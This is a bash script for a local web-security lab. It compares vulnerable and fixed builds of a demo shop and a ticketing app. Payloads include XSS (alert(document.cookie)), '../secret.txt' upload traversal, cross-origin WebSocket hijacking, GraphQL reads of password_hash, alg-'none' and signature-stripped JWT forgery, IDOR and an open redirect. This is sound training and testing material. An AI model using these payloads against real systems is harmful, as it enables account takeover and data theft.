#!/usr/bin/env bash
# proof-s10-s13.sh — stations 10 to 13, and the third-party target.
# Control first, then the attack, both builds, in one terminal.
set -u

PORT=3210
TARGET_PORT=4110
BASE="http://localhost:$PORT"
TARGET="http://127.0.0.1:$TARGET_PORT"
DIR="$(cd "$(dirname "$0")/.." && pwd)"
DATA="$(mktemp -d)"
JAR="$(mktemp)"
TARGET_JAR="$(mktemp)"
BIN="$(mktemp -d)"

cleanup() { [ -n "${PID:-}" ] && kill "$PID" 2>/dev/null; [ -n "${TPID:-}" ] && kill "$TPID" 2>/dev/null; rm -rf "$DATA" "$JAR" "$TARGET_JAR" "$BIN"; }
trap cleanup EXIT

cd "$DIR"
PORT=$PORT DATA_DIR="$DATA" node server.js >/dev/null 2>&1 &
PID=$!
PORT=$TARGET_PORT node target/server.js >/dev/null 2>&1 &
TPID=$!

for _ in $(seq 1 100); do curl -sf "$BASE/api/health" >/dev/null 2>&1 && break; sleep 0.1; done
for _ in $(seq 1 100); do curl -sf "$TARGET/" >/dev/null 2>&1 && break; sleep 0.1; done

say() { printf '\n=== %s\n' "$*"; }
head3() { head -1 /tmp/h.$$; grep -iE '^(location|content-type|content-disposition|x-content-type)' /tmp/h.$$ || true; head -c 320 /tmp/b.$$; echo; }
show() { curl -s -o /tmp/b.$$ -D /tmp/h.$$ "$@"; head3; }

printf 'PNG' > "$BIN/photo.png"
printf '<script>alert(document.cookie)</script>' > "$BIN/evil.html"

say "sign in as bob"
curl -s -o /dev/null -c "$JAR" -X POST "$BASE/login" -H 'content-type: application/json' \
  -d '{"email":"bob@globex.test","password":"bob123"}'

# ---------------------------------------------------------------- s10 upload
say "s10 control (vulnerable): a normal png"
show -b "$JAR" -H 'x-lab-build: vuln' -F "file=@$BIN/photo.png;type=image/png" "$BASE/upload"
URL=$(curl -s -b "$JAR" -H 'x-lab-build: vuln' -F "file=@$BIN/photo.png;type=image/png" "$BASE/upload" | sed -n 's/.*"url": "\([^"]*\)".*/\1/p')
say "s10 control (vulnerable): the uploaded file is served inline"
show "$BASE$URL" -H 'x-lab-build: vuln'

say "s10 control (fixed): the same png"
show -b "$JAR" -H 'x-lab-build: fixed' -F "file=@$BIN/photo.png;type=image/png" "$BASE/upload"

say "s10 attack A (vulnerable): an .html upload, served as a page on this origin"
show -b "$JAR" -H 'x-lab-build: vuln' -F "file=@$BIN/evil.html;filename=evil.html;type=text/html" "$BASE/upload"
show "$BASE/uploads/evil.html" -H 'x-lab-build: vuln'

say "s10 attack A (fixed): the extension is refused"
show -b "$JAR" -H 'x-lab-build: fixed' -F "file=@$BIN/evil.html;filename=evil.html;type=text/html" "$BASE/upload"

say "s10 attack B (vulnerable): filename ../secret.txt writes outside the upload folder"
show -b "$JAR" -H 'x-lab-build: vuln' -F "file=@$BIN/photo.png;filename=../secret.txt;type=text/plain" "$BASE/upload"
echo "file exists at the data root: $(ls "$DATA/secret.txt" 2>/dev/null || echo no)"

say "s10 attack B (fixed): the same filename"
show -b "$JAR" -H 'x-lab-build: fixed' -F "file=@$BIN/photo.png;filename=../secret.txt;type=text/plain" "$BASE/upload"

# ---------------------------------------------------------------- s11 websocket
COOKIE=$(awk '/sid/ {print $6"="$7}' "$JAR")
say "s11 control (vulnerable): bob subscribes to orders:2001 with the right Origin"
node -e "
const ws=require('$DIR/test/ws-client.js');
ws.connect({port:$PORT,headers:{Origin:'http://localhost:$PORT',Cookie:'$COOKIE','x-lab-build':'vuln'},message:{subscribe:'orders:2001'}}).then(r=>console.log(r.status, r.text.split('\n')[0]));
"

say "s11 attack A (vulnerable): the same socket from https://evil.example"
node -e "
const ws=require('$DIR/test/ws-client.js');
ws.connect({port:$PORT,headers:{Origin:'https://evil.example',Cookie:'$COOKIE','x-lab-build':'vuln'},message:{subscribe:'orders:2001'}}).then(r=>console.log('status', r.status, r.text.split('\n')[0]));
"

say "s11 attack A (fixed): the handshake is refused"
node -e "
const ws=require('$DIR/test/ws-client.js');
ws.connect({port:$PORT,headers:{Origin:'https://evil.example',Cookie:'$COOKIE','x-lab-build':'fixed'},message:{subscribe:'orders:2001'}}).then(r=>console.log('status', r.status));
"

say "s11 attack B (vulnerable): bob subscribes to alice's channel orders:1001"
node -e "
const ws=require('$DIR/test/ws-client.js');
ws.connect({port:$PORT,headers:{Origin:'http://localhost:$PORT',Cookie:'$COOKIE','x-lab-build':'vuln'},message:{subscribe:'orders:1001'}}).then(r=>console.log(r.text));
"

say "s11 attack B (fixed): the channel has an owner"
node -e "
const ws=require('$DIR/test/ws-client.js');
ws.connect({port:$PORT,headers:{Origin:'http://localhost:$PORT',Cookie:'$COOKIE','x-lab-build':'fixed'},message:{subscribe:'orders:1001'}}).then(r=>console.log(r.text));
"

# ---------------------------------------------------------------- s12 graphql
say "s12 control (vulnerable): a normal query"
show -b "$JAR" -H 'x-lab-build: vuln' -H 'content-type: application/json' \
  -d '{"query":"{ product(id: 1) { name price_cents } }"}' "$BASE/graphql"

say "s12 attack A (vulnerable): bob asks for alice (user id 1)"
show -b "$JAR" -H 'x-lab-build: vuln' -H 'content-type: application/json' \
  -d '{"query":"{ user(id: 1) { email password_hash } }"}' "$BASE/graphql"

say "s12 attack A (fixed): the same query"
show -b "$JAR" -H 'x-lab-build: fixed' -H 'content-type: application/json' \
  -d '{"query":"{ user(id: 1) { email password_hash } }"}' "$BASE/graphql"

say "s12 attack B (vulnerable): the client asks for its own password hash"
show -b "$JAR" -H 'x-lab-build: vuln' -H 'content-type: application/json' \
  -d '{"query":"{ viewer { email password_hash } }"}' "$BASE/graphql"

say "s12 attack B (fixed): password_hash is not in the shape"
show -b "$JAR" -H 'x-lab-build: fixed' -H 'content-type: application/json' \
  -d '{"query":"{ viewer { email password_hash } }"}' "$BASE/graphql"

# ---------------------------------------------------------------- s13 jwt
TOKEN=$(curl -s -X POST "$BASE/api/token" -H 'content-type: application/json' \
  -d '{"email":"bob@globex.test","password":"bob123"}' | sed -n 's/.*"token": "\([^"]*\)".*/\1/p')

say "s13 control (vulnerable): a real token reads its own subject"
show -H "authorization: Bearer $TOKEN" -H 'x-lab-build: vuln' "$BASE/api/whoami"

say "s13 attack A (vulnerable): alg none, sub 1 (alice)"
FORGED=$(node -e "const b=v=>Buffer.from(JSON.stringify(v)).toString('base64url');console.log(b({alg:'none',typ:'JWT'})+'.'+b({sub:1,email:'alice@acme.test',role:'admin'})+'.')")
show -H "authorization: Bearer $FORGED" -H 'x-lab-build: vuln' "$BASE/api/whoami"

say "s13 attack A (fixed): the same forged token"
show -H "authorization: Bearer $FORGED" -H 'x-lab-build: fixed' "$BASE/api/whoami"

say "s13 attack B (vulnerable): the signature removed from a real token"
UNSIGNED="${TOKEN%.*}."
show -H "authorization: Bearer $UNSIGNED" -H 'x-lab-build: vuln' "$BASE/api/whoami"

say "s13 attack B (fixed): the same token"
show -H "authorization: Bearer $UNSIGNED" -H 'x-lab-build: fixed' "$BASE/api/whoami"

# ---------------------------------------------------------------- target app
say "target control: sam reads his own ticket 1"
curl -s -o /dev/null -c "$TARGET_JAR" -X POST "$TARGET/login" -H 'content-type: application/json' \
  -d '{"email":"sam@ticketbox.test","password":"sam123"}'
show -b "$TARGET_JAR" "$TARGET/tickets/1"

say "target attack: ada reads sam's ticket 1"
curl -s -o /dev/null -c "$TARGET_JAR" -X POST "$TARGET/login" -H 'content-type: application/json' \
  -d '{"email":"ada@ticketbox.test","password":"ada123"}'
show -b "$TARGET_JAR" "$TARGET/tickets/1"
curl -s -b "$TARGET_JAR" "$TARGET/tickets/1" | grep -o 'Internal note:[^<]*'

say "target attack: the search term is reflected as markup"
show "$TARGET/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl -s "$TARGET/search?q=%3Cscript%3Ealert(1)%3C/script%3E" | grep -o '<strong>.*</strong>'

say "target control: invoice id 1 downloads"
show -b "$TARGET_JAR" "$TARGET/invoice?id=1"

say "target NEGATIVE: the invoice id is cast to a number, so traversal never lands"
show -b "$TARGET_JAR" "$TARGET/invoice?id=../../secret.txt"

say "target attack: next=//evil.example leaves the site"
show -X POST "$TARGET/login?next=%2F%2Fevil.example" -H 'content-type: application/json' \
  -d '{"email":"sam@ticketbox.test","password":"sam123"}'
